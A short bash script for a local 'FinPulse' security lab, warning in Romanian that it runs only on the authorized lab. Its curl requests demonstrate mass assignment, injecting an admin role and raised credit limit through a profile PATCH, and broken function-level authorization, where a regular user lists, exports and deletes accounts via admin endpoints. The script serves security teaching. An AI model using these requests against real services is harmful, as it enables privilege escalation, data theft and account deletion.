#!/usr/bin/env bash
# S4 – mass assignment and broken function level authorization
# ⚖️ Doar pe medii autorizate – rulează numai împotriva laboratorului FinPulse local.
set -u
source "$(dirname "$0")/../_lib.sh"
lab_reset
ALICE=$(login "$ALICE_EMAIL" "$ALICE_PW")
show curl -i -s -X PATCH "$BASE/api/v1/profile" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"displayName":"Alice P.","role":"admin","creditLimit":999999}'
VERA=$(login "$VERA_EMAIL" "$VERA_PW")
show curl -i -s "$BASE/api/v1/admin/users" -H "Authorization: Bearer $VERA"
show curl -i -s -X POST "$BASE/api/v1/admin/export" -H "Authorization: Bearer $VERA"
show curl -i -s -X DELETE "$BASE/api/v1/admin/users/2001" -H "Authorization: Bearer $VERA"
